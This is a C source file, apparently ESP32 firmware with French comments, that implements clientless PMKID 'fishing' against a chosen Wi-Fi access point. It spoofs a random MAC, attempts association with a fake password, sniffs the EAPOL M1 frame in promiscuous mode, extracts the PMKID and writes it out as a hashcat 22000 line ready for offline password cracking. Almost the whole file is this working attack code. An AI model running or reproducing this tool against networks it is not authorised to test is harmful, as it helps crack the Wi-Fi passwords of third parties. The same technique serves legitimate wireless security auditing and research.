#include <stdbool.h>
#include <stdint.h>
#include <string.h>
#include "esp_attr.h"
#include "esp_log.h"
#include "esp_netif.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "app_config.h"
#include "eapol.h"
#include "radio.h"

// F15 : PMKID « fishing » sans client, dans la même veine que hcxdumptool : l'ESP32 se
// présente comme un client qui tente de se connecter (mot de passe factice) et lit le
// PMKID dans l'EAPOL M1 que l'AP envoie de toute façon. Seule la trame M1 nous intéresse :
// le handshake échoue ensuite (mauvais mot de passe), ce qui est sans conséquence.

static const char *TAG = "eapol";

/* En-tête 802.11. Le bit Order ajoute un champ HT Control de 4 octets après le champ QoS. */
#define FC_TYPE_MASK        0x000C
#define FC_TYPE_DATA_VAL    0x0008
#define FC_SUBTYPE_MASK     0x00F0
#define FC_QOS_FIRST        8          // subtypes 8..11 : QoS Data
#define FC_QOS_LAST         11
#define FC_TODS_MASK        0x0100
#define FC_FROMDS_MASK      0x0200
#define FC_ORDER_MASK       0x8000
#define HDR_LEN_BASE        24
#define HDR_LEN_QOS         2
#define HDR_LEN_HTCTRL      4

/* LLC-SNAP puis ethertype EAPOL (0x888E). */
#define LLC_SNAP_LEN        8
#define ETHER_TYPE_EAPOL_0  0x88
#define ETHER_TYPE_EAPOL_1  0x8E
#define EAPOL_HDR_LEN       4
#define EAPOL_TYPE_KEY      0x03

/* Descripteur EAPOL-Key (IEEE 802.11-2020 §12.7.2) : type(1) + Key Info(2) + Key Length(2)
 * + Replay Counter(8) + Nonce(32) + IV(16) + RSC(8) + Key ID(8) + MIC(16) + Data Length(2)
 * + Key Data. */
#define EAPOL_KEY_DESC_RSN      0x02
#define EAPOL_KEY_INFO_OFF      1
#define EAPOL_KEY_DATA_LEN_OFF  93
#define EAPOL_KEY_DATA_OFF      95
#define EAPOL_KEY_MIN_LEN       (EAPOL_KEY_DATA_OFF + 2)

#define KEY_INFO_PAIRWISE   0x0008
#define KEY_INFO_INSTALL    0x0040
#define KEY_INFO_ACK        0x0080
#define KEY_INFO_MIC        0x0100

/* KDE constructeur portant le PMKID : 0xDD, longueur, OUI 00:0F:AC, type 4, puis 16 octets. */
#define KDE_TYPE_VENDOR     0xDD
#define KDE_OUI_0           0x00
#define KDE_OUI_1           0x0F
#define KDE_OUI_2           0xAC
#define KDE_OUI_TYPE_PMKID  0x04
#define KDE_HDR_LEN         6
#define KDE_MIN_LEN         20         // OUI(3) + type(1) + PMKID(16)

/* Une seule capture à la fois : l'arbitre radio sérialise les travaux. */
static volatile bool s_active;         // fenêtre d'écoute ouverte (callback armé)
static volatile bool s_found;
static uint8_t s_target[6];
static uint8_t s_sta[6];
static uint8_t s_pmkid[PMKID_LEN];

/* Extrait la trame EAPOL-Key d'une trame data échangée avec le BSSID ciblé. */
static bool IRAM_ATTR extract_eapol(const wifi_promiscuous_pkt_t *pkt, const uint8_t target[6],
                                    const uint8_t **eapol, uint16_t *eapol_len, const uint8_t **sta)
{
    const uint16_t sig_len = pkt->rx_ctrl.sig_len;
    if (sig_len < HDR_LEN_BASE) {
        return false;
    }
    const uint8_t *f = pkt->payload;
    const uint16_t fc = (uint16_t)(f[0] | ((uint16_t)f[1] << 8));
    if ((fc & FC_TYPE_MASK) != FC_TYPE_DATA_VAL) {
        return false;
    }
    const uint8_t *bssid_addr;
    const uint8_t *sta_addr;
    if ((fc & FC_TODS_MASK) != 0 && (fc & FC_FROMDS_MASK) == 0) {          // STA -> AP (M2/M4)
        bssid_addr = f + 4;
        sta_addr = f + 10;
    } else if ((fc & FC_TODS_MASK) == 0 && (fc & FC_FROMDS_MASK) != 0) {   // AP -> STA (M1/M3)
        bssid_addr = f + 10;
        sta_addr = f + 4;
    } else {                                                              // IBSS : hors sujet ici
        bssid_addr = f + 16;
        sta_addr = f + 10;
    }
    if (memcmp(bssid_addr, target, 6) != 0) {
        return false;
    }
    uint16_t hdr_len = HDR_LEN_BASE;
    const uint16_t subtype = (uint16_t)((fc & FC_SUBTYPE_MASK) >> 4);
    if (subtype >= FC_QOS_FIRST && subtype <= FC_QOS_LAST) {
        hdr_len += HDR_LEN_QOS;
        if ((fc & FC_ORDER_MASK) != 0) {
            hdr_len += HDR_LEN_HTCTRL;
        }
    }
    if (sig_len <= (uint16_t)(hdr_len + LLC_SNAP_LEN + EAPOL_HDR_LEN)) {
        return false;
    }
    const uint8_t *p = f + hdr_len;
    if (p[0] != 0xAA || p[1] != 0xAA || p[2] != 0x03 ||
        p[6] != ETHER_TYPE_EAPOL_0 || p[7] != ETHER_TYPE_EAPOL_1) {
        return false;
    }
    const uint8_t *e = p + LLC_SNAP_LEN;
    const uint16_t len = (uint16_t)(sig_len - hdr_len - LLC_SNAP_LEN);
    if (len < EAPOL_HDR_LEN || e[1] != EAPOL_TYPE_KEY) {
        return false;
    }
    *eapol = e;
    *eapol_len = len;
    *sta = sta_addr;
    return true;
}

/* Callback promiscuous (tâche Wi-Fi) : cherche l'EAPOL M1 du BSSID cible et son KDE PMKID. */
static void IRAM_ATTR pmkid_rx_cb(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if (!s_active || s_found) {
        return;
    }
    if (type != WIFI_PKT_DATA) {
        return;
    }
    const uint8_t *eapol;
    uint16_t eapol_len;
    const uint8_t *sta;
    if (!extract_eapol((const wifi_promiscuous_pkt_t *)buf, s_target, &eapol, &eapol_len, &sta)) {
        return;
    }
    const uint8_t *key = eapol + EAPOL_HDR_LEN;
    const uint16_t key_len = (uint16_t)(eapol_len - EAPOL_HDR_LEN);
    if (key_len < EAPOL_KEY_MIN_LEN || key[0] != EAPOL_KEY_DESC_RSN) {
        return;
    }
    const uint16_t info = (uint16_t)(((uint16_t)key[EAPOL_KEY_INFO_OFF] << 8) |
                                     key[EAPOL_KEY_INFO_OFF + 1]);
    const bool pairwise = (info & KEY_INFO_PAIRWISE) != 0;
    const bool msg1 = (info & KEY_INFO_ACK) != 0 && (info & KEY_INFO_MIC) == 0 &&
                      (info & KEY_INFO_INSTALL) == 0;
    if (!pairwise || !msg1) {
        return;
    }
    const uint16_t kdata_len = (uint16_t)(((uint16_t)key[EAPOL_KEY_DATA_LEN_OFF] << 8) |
                                          key[EAPOL_KEY_DATA_LEN_OFF + 1]);
    if (kdata_len < KDE_HDR_LEN + PMKID_LEN ||
        key_len < (uint16_t)(EAPOL_KEY_DATA_OFF + kdata_len)) {
        return;
    }
    const uint8_t *kd = key + EAPOL_KEY_DATA_OFF;
    for (uint16_t i = 0; (uint16_t)(i + KDE_HDR_LEN + PMKID_LEN) <= kdata_len; i++) {
        if (kd[i] != KDE_TYPE_VENDOR || kd[i + 1] < KDE_MIN_LEN ||
            kd[i + 2] != KDE_OUI_0 || kd[i + 3] != KDE_OUI_1 || kd[i + 4] != KDE_OUI_2 ||
            kd[i + 5] != KDE_OUI_TYPE_PMKID) {
            continue;
        }
        const uint8_t *pmkid = kd + i + KDE_HDR_LEN;
        bool nonzero = false;
        for (int k = 0; k < PMKID_LEN; k++) {
            if (pmkid[k] != 0) {
                nonzero = true;
                break;
            }
        }
        if (!nonzero) {
            return;
        }
        memcpy(s_pmkid, pmkid, PMKID_LEN);
        memcpy(s_sta, sta, 6);
        s_found = true;
        return;
    }
}

/* MAC localement administrée (bit 1) et non multicast (bit 0) : évite de s'associer avec
 * l'adresse permanente de la carte sans prétendre à une source cryptographique. */
static void randomize_mac(uint8_t mac[6])
{
    const uint32_t r1 = esp_random();
    const uint32_t r2 = esp_random();
    mac[0] = (uint8_t)((r1 & 0xFE) | 0x02);
    mac[1] = (uint8_t)(r1 >> 8);
    mac[2] = (uint8_t)(r1 >> 16);
    mac[3] = (uint8_t)(r1 >> 24);
    mac[4] = (uint8_t)(r2);
    mac[5] = (uint8_t)(r2 >> 8);
}

static void hex_put(char *out, size_t len, size_t *pos, const uint8_t *b, size_t n)
{
    static const char hex[] = "0123456789abcdef";
    for (size_t i = 0; i < n && *pos + 1 < len; i++) {
        out[(*pos)++] = hex[b[i] >> 4];
        out[(*pos)++] = hex[b[i] & 0x0F];
    }
}

static void str_put(char *out, size_t len, size_t *pos, const char *s)
{
    for (; *s != '\0' && *pos + 1 < len; s++) {
        out[(*pos)++] = *s;
    }
}

/* Hashcat 22000 type 01 (PMKID) : WPA*01*PMKID*BSSID*STA*SSID***MESSAGE_PAIR
 * (MESSAGE_PAIR 01 : capture PMKID, sans paire EAPOL M1+M2). L'ESSID est en hexadécimal,
 * ce qui couvre les noms non imprimables. */
static void format_hc22000(char *out, size_t len, const uint8_t bssid[6], const uint8_t sta[6],
                           const char *ssid, const uint8_t pmkid[PMKID_LEN])
{
    size_t pos = 0;
    str_put(out, len, &pos, "WPA*01*");
    hex_put(out, len, &pos, pmkid, PMKID_LEN);
    str_put(out, len, &pos, "*");
    hex_put(out, len, &pos, bssid, 6);
    str_put(out, len, &pos, "*");
    hex_put(out, len, &pos, sta, 6);
    str_put(out, len, &pos, "*");
    hex_put(out, len, &pos, (const uint8_t *)ssid, strlen(ssid));
    str_put(out, len, &pos, "***01");
    out[pos] = '\0';
}

esp_err_t eapol_pmkid_capture(const uint8_t bssid[6], const char *ssid, uint8_t channel,
                              uint32_t timeout_s, char *line, size_t line_len)
{
    if (bssid == NULL || ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32 ||
        line == NULL || line_len < PMKID_HC22000_LEN) {
        return ESP_ERR_INVALID_ARG;
    }
    if (timeout_s == 0) {
        timeout_s = PMKID_TIMEOUT_S;
    }
    if (timeout_s > PMKID_TIMEOUT_MAX_S) {
        timeout_s = PMKID_TIMEOUT_MAX_S;
    }
    line[0] = '\0';

    esp_err_t err = ESP_OK;
    bool mac_set = false;
    bool configured = false;
    bool promisc = false;
    wifi_config_t w = { 0 };

    uint8_t orig_mac[6];
    err = esp_wifi_get_mac(WIFI_IF_STA, orig_mac);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "PMKID : MAC d'origine illisible (%s)", esp_err_to_name(err));
        return err;
    }
    uint8_t rnd_mac[6];
    randomize_mac(rnd_mac);
    err = esp_wifi_set_mac(WIFI_IF_STA, rnd_mac);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "PMKID : MAC aléatoire refusée (%s)", esp_err_to_name(err));
        return err;
    }
    mac_set = true;

    err = esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "PMKID : canal %u refusé (%s)", (unsigned)channel, esp_err_to_name(err));
        goto cleanup;
    }
    strlcpy((char *)w.sta.ssid, ssid, sizeof w.sta.ssid);
    strlcpy((char *)w.sta.password, PMKID_FAKE_PASS, sizeof w.sta.password);
    w.sta.bssid_set = true;
    memcpy(w.sta.bssid, bssid, 6);
    w.sta.channel = channel;
    w.sta.threshold.authmode = WIFI_AUTH_OPEN;      // l'AP décide du mode réel
    err = esp_wifi_set_config(WIFI_IF_STA, &w);
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "PMKID : configuration STA refusée (%s)", esp_err_to_name(err));
        goto cleanup;
    }
    configured = true;

    memcpy(s_target, bssid, 6);
    s_found = false;
    const wifi_promiscuous_filter_t filt = { .filter_mask = WIFI_PROMIS_FILTER_MASK_DATA };
    err = esp_wifi_set_promiscuous_filter(&filt);
    if (err == ESP_OK) {
        err = esp_wifi_set_promiscuous_rx_cb(pmkid_rx_cb);
    }
    if (err == ESP_OK) {
        err = esp_wifi_set_promiscuous(true);
    }
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "PMKID : mode promiscuous refusé (%s)", esp_err_to_name(err));
        goto cleanup;
    }
    promisc = true;
    s_active = true;

    err = esp_wifi_connect();
    if (err != ESP_OK) {
        ESP_LOGE(TAG, "PMKID : association refusée (%s)", esp_err_to_name(err));
        goto cleanup;
    }
    ESP_LOGW(TAG, "PMKID (lab) : %02x:%02x:%02x:%02x:%02x:%02x \"%s\" canal %u, écoute de M1 %u s",
             (unsigned)bssid[0], (unsigned)bssid[1], (unsigned)bssid[2], (unsigned)bssid[3],
             (unsigned)bssid[4], (unsigned)bssid[5], ssid, (unsigned)channel,
             (unsigned)timeout_s);
    const int64_t deadline = esp_timer_get_time() + (int64_t)timeout_s * 1000000;
    while (!s_found && esp_timer_get_time() < deadline && !radio_should_stop()) {
        vTaskDelay(pdMS_TO_TICKS(PMKID_POLL_MS));
        radio_wdt_reset();
    }
    err = s_found ? ESP_OK : ESP_ERR_NOT_FOUND;

cleanup:
    // Fermer la fenêtre d'écoute AVANT de relire le résultat : plus aucun callback ne peut
    // réécrire s_pmkid pendant la copie.
    s_active = false;
    if (promisc) {
        esp_wifi_set_promiscuous(false);
        esp_wifi_set_promiscuous_rx_cb(NULL);
    }
    esp_wifi_disconnect();
    if (configured) {
        memset(&w, 0, sizeof w);                   // pas de reconnexion automatique après le travail
        esp_wifi_set_config(WIFI_IF_STA, &w);
    }
    if (mac_set) {
        esp_err_t e = esp_wifi_set_mac(WIFI_IF_STA, orig_mac);
        if (e != ESP_OK) {
            ESP_LOGE(TAG, "PMKID : restauration de la MAC impossible (%s)", esp_err_to_name(e));
        }
    }
    esp_netif_t *ppp = esp_netif_get_handle_from_ifkey("PPP_DEF");   // clé de ESP_NETIF_DEFAULT_PPP()
    if (ppp != NULL) {
        esp_netif_set_default_netif(ppp);          // la 4G redevient la route par défaut (F15-T5)
    }

    if (err == ESP_OK) {
        format_hc22000(line, line_len, bssid, s_sta, ssid, s_pmkid);
        ESP_LOGW(TAG, "PMKID capturé pour \"%s\"", ssid);
    } else if (err == ESP_ERR_NOT_FOUND) {
        ESP_LOGW(TAG, "PMKID : aucun M1 avec PMKID de \"%s\" en %u s (AP sans KDE PMKID ?)",
                 ssid, (unsigned)timeout_s);
    }
    return err;
}
